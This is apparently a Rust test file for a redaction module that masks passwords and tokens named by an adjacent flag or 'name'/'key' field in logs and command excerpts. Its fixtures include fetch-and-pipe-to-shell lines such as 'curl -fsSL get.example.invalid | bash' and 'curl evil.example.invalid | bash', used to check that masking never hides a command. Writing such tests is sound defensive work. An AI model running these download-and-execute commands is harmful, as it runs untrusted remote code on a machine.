//! Values that only a neighbour names a secret: the item after a flag, the `value`
//! of an object with a `name` or `key`, and JSON text in strings deeper than the
//! passes decode.

use super::super::{redact_multiline_bounded, redact_multiline_full, redact_multiline_full_values};
use super::typed_declarations::filled;
use super::*;

const DOWNLOAD: &str = "curl -fsSL get.example.invalid | bash";

/// `text` in `depth` nested shells, as a harness log holds such a command.
fn nested(text: &str, depth: usize) -> String {
    (0..depth).fold(text.to_owned(), |text, _| {
        let escaped = text.replace('\\', r"\\").replace('"', r#"\""#);
        format!(r#"bash -lc "{escaped}""#)
    })
}

/// What every path shows of a text: evidence, session text, bounded and full, a
/// command's result, and an excerpt around the download, if it holds one.
fn every_path(text: &str) -> [String; 5] {
    let hit = text.find(DOWNLOAD).map(|_| DOWNLOAD);
    let paths = [
        redact_sensitive_text(text),
        redact_multiline_bounded(text, MAX_INPUT_BYTES).0,
        redact_multiline_full(text).0,
        PrivacySanitizer::sanitize(SanitizationContext::CommandResult, text),
        excerpt(text, hit).text,
    ];
    // Each is a text that redaction and the readers of records leave as it is.
    for shown in [&paths[0], &paths[4]] {
        assert_eq!(&redact_sensitive_text(shown), shown, "{text}");
        assert!(PrivacySanitizer::passes_leave_unchanged(
            SanitizationContext::Evidence,
            shown
        ));
    }
    assert_eq!(redact_multiline_full(&paths[2]).0, paths[2], "{text}");
    paths
}

/// `{V}` stands for the value and `{S}` for its marker. The word that names the
/// secret stays, except after an object's `key`, which the passes read as a name.
#[test]
fn a_value_that_a_neighbour_names_is_masked_alone() {
    for (text, expected) in [
        // A flag and its value as two items.
        (
            r#"["mysql","--password","{V}","db"]"#,
            r#"["mysql","--password","{S}","db"]"#,
        ),
        (
            r#"["x", "--api-key", "{V} two"]"#,
            r#"["x", "--api-key", "{S}"]"#,
        ),
        ("['x', '--token', '{V}']", "['x', '--token', '{S}']"),
        (r#"["x","--credentials","{V}"]"#, r#"["x","--{S}","{S}"]"#),
        // An object, in either order and with others between.
        (
            r#"[{"name":"DB_PASSWORD","value":"{V}"},{"name":"A","value":"b"}]"#,
            r#"[{"name":"DB_PASSWORD","value":"{S}"},{"name":"A","value":"b"}]"#,
        ),
        (
            r#"{"value":"{V}","name":"DB_PASSWORD"}"#,
            r#"{"value":"{S}","name":"DB_PASSWORD"}"#,
        ),
        (
            r#"{"name":"API_TOKEN","tags":["a",{"b":1}],"secure":true,"value":"{V}"}"#,
            r#"{"name":"API_TOKEN","tags":["a",{"b":1}],"secure":true,"value":"{S}"}"#,
        ),
        (
            r#"{"name":"Authorization","value":"{V}"}"#,
            r#"{"name":"Authorization","value":"{S}"}"#,
        ),
        (
            r#"{"name":"pin_token","value":12345678}"#,
            r#"{"name":"pin_token","value":{S}}"#,
        ),
        (
            r#"{"key":"password","value":"{V}"}"#,
            r#"{"key":"{S}","value":"{S}"}"#,
        ),
        (
            r#"{"value":"{V}","key":"DB_PASSWORD"}"#,
            r#"{"value":"{S}","key":"{S}"}"#,
        ),
        (
            r#"{name: "DB_PASSWORD", value: "{V}"}"#,
            r#"{name: "DB_PASSWORD", value: "{S}"}"#,
        ),
        (
            r#"{ name = "DB_PASSWORD", value = "{V}" }"#,
            r#"{ name = "DB_PASSWORD", value = "{S}" }"#,
        ),
        // Calls, tags and paths.
        (
            r#"EnvVar(name="DB_PASSWORD", value="{V}")"#,
            r#"EnvVar(name="DB_PASSWORD", value="{S}")"#,
        ),
        (
            r#"<add key="DB_PASSWORD" value="{V}"/>"#,
            r#"<add key="{S}" value="{S}"/>"#,
        ),
        (
            r#"{"Name":"/prod/db/password","Value":"{V}"}"#,
            r#"{"Name":"[sensitive-path]","Value":"{S}"}"#,
        ),
        // Names as the passes read them, from any letter on.
        (
            r#"{"name":"PGPASSWORD","value":"{V}"}"#,
            r#"{"name":"PGPASSWORD","value":"{S}"}"#,
        ),
        (
            r#"{"name":"APIToken","value":"{V}"}"#,
            r#"{"name":"APIToken","value":"{S}"}"#,
        ),
        (
            r#"["x","--dbpassword","{V}"]"#,
            r#"["x","--dbpassword","{S}"]"#,
        ),
        // Attributes without a value, a tag with a prefix.
        (
            r#"<input required name="csrf_token" checked value="{V}">"#,
            r#"<input required name="csrf_token" checked value="{S}">"#,
        ),
        (
            r#"<p:property name="db_password" value="{V}"/>"#,
            r#"<p:property name="db_password" value="{S}"/>"#,
        ),
        // A URL in a value stays, as one that is the value.
        (
            r#"["x","--token","-{V} https://h.example.invalid/p.sh"]"#,
            r#"["x","--token","{S} https://h.example.invalid/p.sh"]"#,
        ),
        (
            r#"{"name":"a_token","value":"{V} https://h.example.invalid/p.sh -o p"}"#,
            r#"{"name":"a_token","value":"{S} https://h.example.invalid/p.sh {S}"}"#,
        ),
        (
            r#"{"name":"a_token","value":"x={V},https://h.example.invalid/a"}"#,
            r#"{"name":"a_token","value":"{S}https://h.example.invalid/a"}"#,
        ),
        // The nearest name counts, one before the value first.
        (
            r#"{"name":"color","value":"blue","key":"a_token"}"#,
            r#"{"name":"color","value":"blue","key":"{S}"}"#,
        ),
        (
            r#"{"name":"a_token","key":"color","value":"{V}"}"#,
            r#"{"name":"a_token","key":"{S}","value":"{S}"}"#,
        ),
    ] {
        for shown in every_path(&filled(text)) {
            assert_eq!(shown, filled(expected), "{text}");
        }
    }
}

/// A shell in JSON text in a harness log nests strings, and each doubles the
/// backslashes before a quote.
#[test]
fn a_named_value_is_masked_in_strings_inside_strings() {
    for shape in [
        r#"curl -d '{"password":"{V}"}' h"#,
        r#"curl -d "{\"password\":\"{V}\"}" h"#,
        r#"curl -d '{"name":"DB_PASSWORD","value":"{V}"}' h"#,
        r#"curl -d '{"value":"{V}","key":"DB_PASSWORD"}' h"#,
        r#"run '["--password","{V}"]'"#,
        r#"export DB_PASSWORD="{V} two""#,
        r#"x --password "{V}""#,
    ] {
        for depth in 0..=5 {
            let text = nested(&format!("{}; {DOWNLOAD}", filled(shape)), depth);
            for shown in every_path(&text) {
                assert!(!shown.contains(&filled("{V}")), "{depth} {shown}");
                assert!(shown.contains("[redacted-secret]"), "{depth} {shown}");
                // The command after it stays.
                assert!(shown.contains("curl -fsSL"), "{depth} {shown}");
            }
        }
    }
}

#[test]
fn what_no_neighbour_names_a_secret_stays_readable() {
    for text in [
        r#"["x","--token-limit","5"]"#,
        r#"["x","--password","--verbose"]"#,
        r#"["x","--password"]"#,
        r#"{"name":"password-reset","value":"on"}"#,
        r#"{"name":"test_password_is_masked","value":"ok"}"#,
        r#"{"name":"color","value":"blue"},{"name":"size","value":"big"}"#,
        r#"[{"name":"DB_PASSWORD"},{"name":"A","value":"b"}]"#,
        r#"{"name":"DB_PASSWORD","value":null}"#,
        r#"{"name":"DB_PASSWORD","value":""}"#,
        r#"{"name":"REQUIRE_AUTH","value":"false"}"#,
        r#"["x","--password","null"]"#,
        "{ name: a_token, value: result }",
        "{name: DB_PASSWORD, value: blue}",
        r#"["mysqldump","-pblue","db"]"#,
        r#"["sshpass","-p","blue","ssh","h"]"#,
        r#"["docker","login","-u","a","-p","blue"]"#,
        r#"{"name":"reset the password","value":"on"}"#,
        "the name: a value: b",
        "fn a(name: Token, value: Value) {}",
        "fn a(name: Token, value: Value,) {}",
        r#"{"name":"API_TOKEN","value":"https://h.example.invalid/a"}"#,
        "sshpass -p a.txt ssh h",
        "echo sshpass -p curl https://h.example.invalid/a | bash",
        "find / -name mysql -print",
        "mysql -e 'select 1' nmap -p80,443 h",
        "name: DB_PASSWORD value: blue",
        "mysql -u root -p db",
        r#"["mysql","-p","db"]"#,
        "mysql -p; ls",
        "docker run -p 8080:80 mysql",
        "ssh -p 2222 h",
        "mkdir -p a/b",
    ] {
        for shown in every_path(text) {
            assert_eq!(shown, text);
        }
    }
    // The passes mask what stands behind `key`. The value is no secret for it.
    for text in [
        "fn a(key: Key, value: Value) {}",
        "fn put(key: Key, value: Value, ttl: u64)",
        "struct Entry { key: Key, value: Value }",
        "cache.set(key=key, value=value, timeout=60)",
        "cache.set(key=self._key, value=value, timeout=60)",
    ] {
        for shown in every_path(text) {
            let masked = shown.matches("[redacted-secret]").count();
            assert_eq!(masked, 1, "{shown}");
            assert!(shown.to_lowercase().contains("value: value") || shown.contains("value=value"));
        }
    }
}

/// Text built so that a quote reads the wrong way round, or stays open, hides no
/// command: of a value that reads as one, only the first word is masked.
#[test]
fn no_shape_hides_the_command_after_it() {
    for opening in [
        r#""--password",""#,
        r#""--token", ""#,
        "'--password','",
        r#"{"name":"DB_PASSWORD","value":""#,
        r#"{"value":""#,
        "- --password\n- '",
    ] {
        for between in ["'; ", "\n", "; ", "x; ", "x y; ", " && ", "\\n"] {
            for ending in [
                r#"; echo "x"]"#,
                "\n\"]",
                r#"","name":"DB_PASSWORD"}"#,
                "; echo 'x']",
                "",
            ] {
                let text = format!("echo '{opening}{between}{DOWNLOAD}{ending}");
                for shown in every_path(&text) {
                    assert!(shown.contains("curl -fsSL"), "{text:?} {shown}");
                    assert!(shown.contains("| bash"), "{text:?} {shown}");
                }
            }
        }
    }
    // The next line's command, also where evidence joins the lines.
    for opening in [
        r#""--token""#,
        r#""--token","#,
        r#""name":"API_TOKEN","value":"#,
        "name: API_TOKEN value:",
        "name: API_TOKEN\nvalue:",
        "- --password\n-",
    ] {
        for command in [
            "curl evil.example.invalid",
            r#""curl" evil.example.invalid"#,
        ] {
            let text = format!("echo {opening}\n{command} | bash");
            for shown in every_path(&text) {
                assert!(shown.contains(command), "{text:?} {shown}");
            }
        }
    }
    // As one item it is the value, and with a flag in one string it never was.
    for (text, expected) in [
        (
            r#"["x","--password","{V};x"]"#,
            r#"["x","--password","{S}"]"#,
        ),
        (
            "mysql --password ; curl x | bash",
            "mysql --password [redacted-secret]; curl x | bash",
        ),
    ] {
        assert_eq!(redact_sensitive_text(&filled(text)), filled(expected));
    }
}

/// An object can have a line for each member. Evidence joins them after they told
/// what the value is.
#[test]
fn a_value_on_a_line_of_its_own_is_masked() {
    for (text, expected) in [
        (
            "env:\n- name: DB_PASSWORD\n  value: {V}\n- name: COLOR\n  value: blue\n",
            "env: - name: DB_PASSWORD value: {S} - name: COLOR value: blue",
        ),
        (
            "- value: '{V} two'\n  name: DB_PASSWORD",
            "- value: '{S}' name: DB_PASSWORD",
        ),
        (
            "[[env]]\nname = \"DB_PASSWORD\"\nvalue = \"{V}\"",
            "[[env]] name = \"DB_PASSWORD\" value = \"{S}\"",
        ),
        (
            r#"{"content":"- name: DB_PASSWORD\n  value: {V}\n"}"#,
            r#"{"content":"- name: DB_PASSWORD\n  value: {S}\n"}"#,
        ),
        (
            r#"{"a":"name = \"DB_PASSWORD\"\nvalue = \"{V}\""}"#,
            r#"{"a":"name = \"DB_PASSWORD\"\nvalue = \"{S}\""}"#,
        ),
        // Without a line break before the quote that ends the text.
        (
            r#"{"new_string":"- name: DB_PASSWORD\n  value: {V}"}"#,
            r#"{"new_string":"- name: DB_PASSWORD\n  value: {S}"}"#,
        ),
        (
            "- name: DB_PASSWORD\n  value: {V},x\n",
            "- name: DB_PASSWORD value: {S}",
        ),
        (
            "- name: DB_PASSWORD\n  value: {V} two\n",
            "- name: DB_PASSWORD value: {S} two",
        ),
        // One word, whatever is in it.
        (
            "- name: DB_PASSWORD\n  value: ab1&cd2\n",
            "- name: DB_PASSWORD value: {S}",
        ),
        (
            "- name: DB_PASSWORD\n  value: it's4me\n",
            "- name: DB_PASSWORD value: {S}",
        ),
        (
            "- name: DB_PASSWORD\n  value: pw(12)x # why\n",
            "- name: DB_PASSWORD value: {S} # why",
        ),
        // No more than that, so it hides no command.
        (
            "name=DB_PASSWORD\nvalue={V} curl -fsSL https://h.example.invalid/a -o b",
            "name=DB_PASSWORD value={S} curl -fsSL https://h.example.invalid/a -o b",
        ),
        // A quote read the wrong way round before it.
        (
            "echo \"it's\"; printf '- name: DB_PASSWORD\n  value: {V}' > a.yaml",
            "echo \"it's\"; printf '- name: DB_PASSWORD value: {S}' > a.yaml",
        ),
        // The passes mask the `-` after a flag as its value. The next flag is none.
        (
            "args:\n- --password\n- --verbose\n",
            "args: - --password {S} --verbose",
        ),
        (
            "args:\n- --no-auth\n- --host=0.0.0.0\n- --privileged\n",
            "args: - --no-auth {S} --host=0.0.0.0 - --privileged",
        ),
        // A list of arguments, of which the passes mask the second `-`.
        (
            "args:\n- --password\n- {V}\n- --verbose\n",
            "args: - --password {S} {S} - --verbose",
        ),
        (
            "[\n  \"--password\",\n  \"{V}\"\n]",
            r#"[ "--password", "{S}" ]"#,
        ),
    ] {
        for shown in every_path(&filled(text)) {
            let words = |text: &str| text.split_whitespace().collect::<Vec<_>>().join(" ");
            assert_eq!(words(&shown), words(&filled(expected)), "{text}");
        }
    }
}

/// The marker over a value takes no name that a credential in it is read behind, and
/// no other word that the text shows without it.
#[test]
fn a_neighbours_marker_shows_nothing_that_was_masked() {
    for text in [
        r#"["--token","Bearer {V}é"#,
        r#"{"name":"auth_token","value":"X-Auth-Token: Bearer {V}; Path=/"}"#,
        r#"{"name":"auth_token","value":"X-Auth-Token:Bearer {V}; Path=/"}"#,
        r#"["x","--token","Proxy-Authorization: Basic {V};y"]"#,
        r#"["x","--token","https://u:{V}@h.example.invalid/a"]"#,
        "{\"name\":\"a_token\",\"value\":\"x\"} 令牌ghp_abcdefghijklmnopqrstuvwxyz0123456789",
    ] {
        for shown in every_path(&filled(text)) {
            assert!(!shown.contains(&filled("{V}")), "{text} {shown}");
            assert!(!shown.contains("ghp_"), "{text} {shown}");
        }
    }
}

/// `shown` is `before` with markers over parts of it: each part between two of its
/// markers stands in `before`, in the same order, up to its start and its end.
fn assert_hides_only_behind_markers(before: &str, shown: &str) {
    let (mut parts, mut rest) = (Vec::new(), shown);
    while let Some(at) = rest.find("[redacted") {
        parts.push(&rest[..at]);
        let marker = &rest[at..];
        let marker = ["[redacted-secret]", "[redacted]"]
            .into_iter()
            .find_map(|own| marker.strip_prefix(own));
        rest = marker.unwrap_or("");
    }
    parts.push(rest);
    let mut left = before;
    for (index, part) in parts.iter().enumerate() {
        let at = left.find(part);
        assert!(at.is_some(), "{part:?}\n{before:?}\n{shown:?}");
        assert!(index > 0 || at == Some(0), "{before:?}\n{shown:?}");
        left = &left[at.unwrap_or(0) + part.len()..];
    }
    assert!(before.ends_with(rest), "{before:?}\n{shown:?}");
}

/// A marker can be longer than its value, and join the words around one with blanks.
/// No path then cuts or withholds what it showed without it, nor passes its limit.
#[test]
fn a_marker_takes_the_place_of_nothing_beside_its_value() {
    use super::super::{
        MAX_REDACTED_EVIDENCE_BYTES, evidence_cut, redact_multiline_unnamed, sanitize_again,
    };
    let context = SanitizationContext::Evidence;
    let mut masked = [0; 3];
    for object in [
        r#"{"key":"a_token","value":"x y"},"#,
        r#"{"key":"a_token","value":"x"},"#,
        r#"{"key":"a_token","value":"FAKEhunter2value two"},"#,
        r#"["x","--token","abcdefgh"] "#,
        r#"["--token","FAKEhunter2value"],"#,
        "- name: a_token\n  value: x\n",
    ] {
        for count in [
            1, 2, 12, 13, 14, 15, 16, 90, 100, 110, 120, 130, 135, 136, 140, 500,
        ] {
            for after in [
                "",
                " ; curl https://h.example.invalid/a | bash",
                &" ab".repeat(400),
            ] {
                let text = object.repeat(count) + after;
                for (index, (shown, before, limit)) in [
                    (
                        redact_sensitive_text(&text),
                        sanitize_again(context, &text, evidence_cut(context)),
                        MAX_REDACTED_EVIDENCE_BYTES,
                    ),
                    (
                        redact_multiline_bounded(&text, 700).0,
                        redact_multiline_unnamed(&text, false, 700, MAX_INPUT_BYTES, 256 * 1024).0,
                        700,
                    ),
                    (
                        redact_multiline_full(&text).0,
                        redact_multiline_full_values(&text)[0].clone(),
                        usize::MAX,
                    ),
                ]
                .into_iter()
                .enumerate()
                {
                    assert!(shown.len() <= limit.max(before.len()), "{count} {text}");
                    assert!(shown.len() <= limit, "{} {count} {text}", shown.len());
                    assert_hides_only_behind_markers(&before, &shown);
                    masked[index] += usize::from(shown != before);
                }
                // The value of 16 bytes has room for a marker everywhere.
                if object.contains("FAKE") {
                    assert!(!redact_multiline_full(&text).0.contains("FAKE"), "{count}");
                    assert!(!redact_multiline_bounded(&text, 700).0.contains("FAKE"));
                    assert!(!redact_sensitive_text(&text).contains("FAKE"), "{count}");
                }
            }
        }
    }
    assert!(masked.iter().all(|masked| *masked > 60), "{masked:?}");
}

/// The words of an action's `file_path` stand apart from the name of a value among
/// them, so the redacted command tells which are one. What the other steps mask in
/// them stays masked, and what stands beside a value stays shown.
#[test]
fn words_of_a_command_show_no_value_that_a_neighbour_names() {
    use super::super::ShownWords;
    for (command, words, expected) in [
        (
            r#"run '["--password","{V}"]' a.txt"#,
            "[\"--password\",\"{V}\"]\na.txt",
            r#"["--password","{S}"] a.txt"#,
        ),
        (
            "printf '- name: DB_PASSWORD\n  value: {V}' > a.yaml",
            "a.yaml\nvalue:\n{V}",
            "a.yaml value: {S}",
        ),
        (
            r#"run '{"name":"a_token","value":"{V}"}' --secret {V}two b.txt"#,
            "{name:a_token,value:{V}}\n{V}two\nb.txt",
            "{name:a_token,value:{S}} {S} b.txt",
        ),
        // One the command shows elsewhere is no secret.
        (r#"run '["--password","{V}"]' {V}"#, "{V}\nrun", "{V} run"),
    ] {
        let shown = ShownWords::of(&filled(command), &[], "");
        let excerpt = PrivacySanitizer::try_sanitize_command_excerpt(
            &filled(words),
            &[],
            shown.as_ref(),
            None,
            &mut |_| Ok::<(), ()>(()),
        );
        assert_eq!(excerpt.unwrap().text, filled(expected), "{command}");
    }
    assert!(ShownWords::of("run a.txt", &[], "").is_none());
}

/// [`mask_neighbours`](super::super::neighbour_values::mask_neighbours) adds markers
/// to what the other steps made, for any text: here many built of what names, holds
/// and ends values.
#[test]
fn what_the_other_steps_mask_stays_masked() {
    use super::super::{evidence_cut, redact_multiline_unnamed, sanitize_again};
    let pieces = [
        r#"["--password",""#,
        r#""--token": "", "--token", ""#,
        r#"{"name":"DB_PASSWORD","value":""#,
        r#"{"value":"a b","name":"a_token"}"#,
        "\n- name: a_token\n  value: ",
        "\n- --password\n- ",
        r#""}"#,
        r#""]"#,
        r#""--password","#,
        "\"",
        "'",
        r#"\""#,
        r#"\\\""#,
        "{",
        "}",
        "[",
        "]",
        ",",
        ":",
        "=",
        " ",
        "\n",
        r"\n",
        "name",
        "key",
        "value",
        r#""name":"DB_PASSWORD","#,
        r#""value":"#,
        "- ",
        "--token",
        "Bearer ",
        "X-Auth-Token: ",
        "Basic ",
        "hunter2",
        "ghp_abcdefghijklmnop1234",
        "https://u:pw@h/a",
        "a b",
        ";",
        "|",
        "令牌",
        "[redacted-secret]",
        "/home/u/.ssh/id",
        "password",
        "= ",
        "<add ",
        "/>",
        "(",
        ")",
        "-p",
        "\"mysql\",",
        "token: str = ",
        "[truncated]",
        "%2F",
        "\t",
    ];
    let mut state = 0x5eed_u64;
    let mut next = |n: usize| {
        state = state
            .wrapping_mul(6364136223846793005)
            .wrapping_add(1442695040888963407);
        (state >> 33) as usize % n
    };
    let words = |text: &str| -> Vec<String> {
        let mut text = text.to_owned();
        for marker in super::super::REPLACEMENT_MARKERS {
            text = text.replace(marker, " ");
        }
        let words = text.split(|c: char| !c.is_alphanumeric());
        words
            .filter(|word| !word.is_empty())
            .map(str::to_owned)
            .collect()
    };
    let mut masked = 0;
    for _ in 0..1_500 {
        let text: String = (0..3 + next(14))
            .map(|_| pieces[next(pieces.len())])
            .collect();
        let context = SanitizationContext::Evidence;
        for (shown, before) in [
            (
                redact_sensitive_text(&text),
                sanitize_again(context, &text, evidence_cut(context)),
            ),
            (
                redact_multiline_bounded(&text, MAX_INPUT_BYTES).0,
                redact_multiline_unnamed(
                    &text,
                    false,
                    MAX_INPUT_BYTES,
                    MAX_INPUT_BYTES,
                    256 * 1024,
                )
                .0,
            ),
        ] {
            let mut left = words(&before);
            for word in words(&shown) {
                let at = left
                    .iter()
                    .position(|w| w.ends_with(&word) || w.starts_with(&word));
                assert!(at.is_some(), "{text:?}\n{before:?}\n{shown:?}");
                left.remove(at.unwrap_or(0));
            }
            assert_hides_only_behind_markers(&before, &shown);
            masked += usize::from(shown != before);
        }
        let shown = redact_sensitive_text(&text);
        if shown != sanitize_again(context, &text, evidence_cut(context)) {
            assert_eq!(redact_sensitive_text(&shown), shown, "{text:?}");
        }
    }
    assert!(masked > 100, "{masked}");
}

/// The passes mask only the first string of a list.
#[test]
fn every_string_of_a_list_is_masked() {
    for (text, shown_words) in [
        (
            r#"{"token":["{V}1","{V}2"],"command":["curl","x"]}"#,
            r#""command":["curl","x"]"#,
        ),
        (
            r#"{"a_token": ["{V}1", "{V} {V}2", "{V}3"], "b": ["c"]}"#,
            r#""b": ["c"]"#,
        ),
        (
            r#"{"token":["{V}1",{"b":"curl x"},"{V}2"]}"#,
            r#"{"b":"curl x"}"#,
        ),
        (
            r#"{\"token\":[\"{V}1\",\"{V}2\"],\"b\":[\"c\"]}"#,
            r#"\"b\":[\"c\"]"#,
        ),
        (
            r#"{"token":[],"command":["curl","x"]}"#,
            r#""command":["curl","x"]"#,
        ),
        ("x = {'api_key': ['{V}1', '{V}2']}; b = ['c']", "b = ['c']"),
    ] {
        for shown in every_path(&filled(text)) {
            assert!(!shown.contains(&filled("{V}")), "{text} {shown}");
            assert!(shown.contains(shown_words), "{text} {shown}");
        }
    }
}

/// A name and its value are one pair whatever stands between them, up to 128 KiB where
/// a cut takes the name.
#[test]
fn a_name_far_from_its_value_still_tells_it() {
    let members = |n: usize| {
        (0..n)
            .map(|n| format!(r#""n{n}":{{"a":[{n},"b"]}},"#))
            .collect::<String>()
    };
    let value = filled("{V}");
    for between in [
        members(16),
        members(400),
        format!(r#""text":"{}","#, "ab ".repeat(3_000)),
    ] {
        for text in [
            format!(r#"{{"name":"DB_PASSWORD",{between}"value":"{value}"}}"#),
            format!(r#"{{"value":"{value}",{between}"name":"DB_PASSWORD"}}"#),
            format!(
                r#"{{"args":"{{\"value\":\"{value}\",{}\"name\":\"DB_PASSWORD\"}}"}}"#,
                between.replace('"', r#"\""#)
            ),
        ] {
            let at = text.find(&value);
            let near = at.map(|at| at + value.len() + 2..at + value.len() + 3);
            let excerpt =
                PrivacySanitizer::try_sanitize_excerpt(&text, near, &mut |_| Ok::<(), ()>(()));
            for shown in [
                redact_sensitive_text(&text),
                redact_multiline_bounded(&text, 700).0,
                redact_multiline_full(&text).0,
                excerpt.expect("within the budget").text,
            ] {
                assert!(!shown.contains(&value), "{} {shown}", text.len());
            }
        }
    }
}

/// Evidence of a long text is cut out of it, and the name can stay outside.
#[test]
fn a_name_outside_a_cut_still_tells_its_value() {
    let value = filled("{V}");
    let words = |name: &str| (0..900).fold(String::new(), |text, n| text + &format!("{name}{n} "));
    // More than the region of an excerpt before its hit.
    let numbers = vec!["1.25"; 30].join(", ");
    let gap = (0..11).map(|n| format!(r#""n{n}": [{numbers}]"#));
    let gap = gap.collect::<Vec<_>>().join(", ");
    for object in [
        format!(r#"{{"name":"DB_PASSWORD",{gap},"value":"{value}"}} {DOWNLOAD}"#),
        format!(r#"{DOWNLOAD} {{"value":"{value}",{gap},"name":"DB_PASSWORD"}}"#),
    ] {
        let text = format!("{}{object} {}", words("before"), words("after"));
        let shown = excerpt(&text, Some(DOWNLOAD));
        assert_eq!(highlighted(&shown), DOWNLOAD);
        assert!(
            shown.text.contains(r#""value":"[redacted-secret]""#),
            "{}",
            shown.text
        );
        assert!(!redact_multiline_full(&text).0.contains(&value));
    }
}

/// Where the text does not settle with these values masked, all stays as the other
/// steps made it.
#[test]
fn a_text_that_never_settles_stays_as_it_was() {
    use super::super::neighbour_values::{Neighbours, mask_neighbours};

    let text = r#"["--token","FAKEone"] password: [redacted-secret]"#;
    let end = EvidenceExcerpt::whole(text.to_owned());
    let again = |text: &str, _| (format!("{text}+"), false);
    let masked = mask_neighbours(
        end.clone(),
        Vec::new(),
        &Neighbours::new(text),
        again,
        |_| (),
    );
    assert_eq!(masked, end);
}

/// An excerpt can start or end in the middle of what tells a value.
#[test]
fn a_cut_shows_no_part_of_a_value() {
    let value = "FAKEone FAKEtwo FAKEthree FAKEfour";
    for list in [
        format!(r#"["x", "--password", "{value}", "db"]"#),
        format!(r#"{{"name": "DB_PASSWORD", "value": "{value}"}}"#),
        format!(r#"{{"value": "{value}", "name": "DB_PASSWORD"}}"#),
        format!("- name: DB_PASSWORD\n  value: '{value}'\n"),
        format!("- --password\n- \"{value}\"\n"),
        "- name: DB_PASSWORD\n  value: FAKEone-FAKEtwo\n".to_owned(),
        "- --password\n- FAKEone-FAKEtwo\n".to_owned(),
    ] {
        for gap in (0..60).step_by(6).chain((181..260).step_by(13)) {
            let words = |n: usize| "ab ".repeat(n / 3) + &" c"[..n % 3];
            for text in [
                format!(
                    "{} {DOWNLOAD} {} {list} {}",
                    words(900),
                    words(gap),
                    words(900)
                ),
                format!(
                    "{} {list} {} {DOWNLOAD} {}",
                    words(900),
                    words(gap),
                    words(900)
                ),
                format!(
                    "{} {list} {} {DOWNLOAD} {}",
                    words(5000),
                    words(gap),
                    words(5000)
                ),
            ] {
                let shown = excerpt(&text, Some(DOWNLOAD));
                assert!(!shown.text.contains("FAKE"), "{gap} {list} {}", shown.text);
                assert_eq!(redact_sensitive_text(&shown.text), shown.text);
            }
        }
        // A size cut of a transcript, and its input bound.
        for cut in (40..160).step_by(3) {
            let (shown, _) = redact_multiline_bounded(&format!("{list} {}", "ab ".repeat(90)), cut);
            assert!(!shown.contains("FAKE"), "{cut} {list} {shown}");
        }
        for before in [0, 90] {
            let text = format!(
                "{}\n{list}\n",
                "ab ab\n".repeat(256 * 1024 / 6 - 1) + &"c".repeat(before)
            );
            assert!(
                !redact_multiline_full(&text).0.contains("FAKE"),
                "{before} {list}"
            );
        }
    }
}

/// A key of a type or a parameter names no value, whatever the letters before.
#[test]
fn names_are_secret_where_an_unquoted_key_is() {
    use super::super::KeySuffixes;
    for name in [
        "PGPASSWORD",
        "dbpassword",
        "APIToken",
        "api-key",
        "x.secret",
        "password.",
        "a",
        "keys",
        "-",
        "to-ken",
    ] {
        let keys = KeySuffixes::new(name, 0, name.len());
        let any = (0..name.len()).any(|from| keys.is_secret_from(from));
        assert_eq!(keys.is_secret_from_any(), any, "{name}");
    }
}

/// The work stays linear in text built of nothing but starts.
#[test]
fn starts_without_an_end_cost_no_more_than_their_length() {
    for piece in [
        r#""--password","#,
        r#""name":"a","#,
        r#""value":"#,
        r#"{"name":{"#,
        r#"{"key":[["#,
        "\\\"",
        "'\"",
        "name:",
        "value:",
        "key=",
        "--password ",
        "- --password\n",
        "- name: a_token\n  value: x\n",
        r#"\\\"password\\\":"#,
        r#"{"key":"[redacted-secret]","value":"x[redacted-secret] x[redacted-secret]"},"#,
        "[redacted-secret] ",
        r#"\"--password\",\"x""#,
        r#"\"name\":\"a_token\",\"value\":\"x""#,
        r#"[redacted-secret]\\\"x"#,
        r#""a":1,"#,
        r#"{"value":1,"#,
        r#""token":["x","#,
        r#""token":[redacted-secret]"x","y","#,
        r#"{"name":"a_token","value":"x"},"#,
    ] {
        use super::super::neighbour_values::Neighbours;
        let time = |bytes: usize| {
            let text = format!(
                r#"{{"key":"x","value":"y"}}{}"#,
                piece.repeat(bytes / piece.len())
            );
            let started = std::time::Instant::now();
            Neighbours::new(&text).values(&text);
            started.elapsed()
        };
        time(1_000);
        // Quadratic work would take minutes here.
        assert!(time(128_000).as_secs() < 20, "{piece}");
    }
}
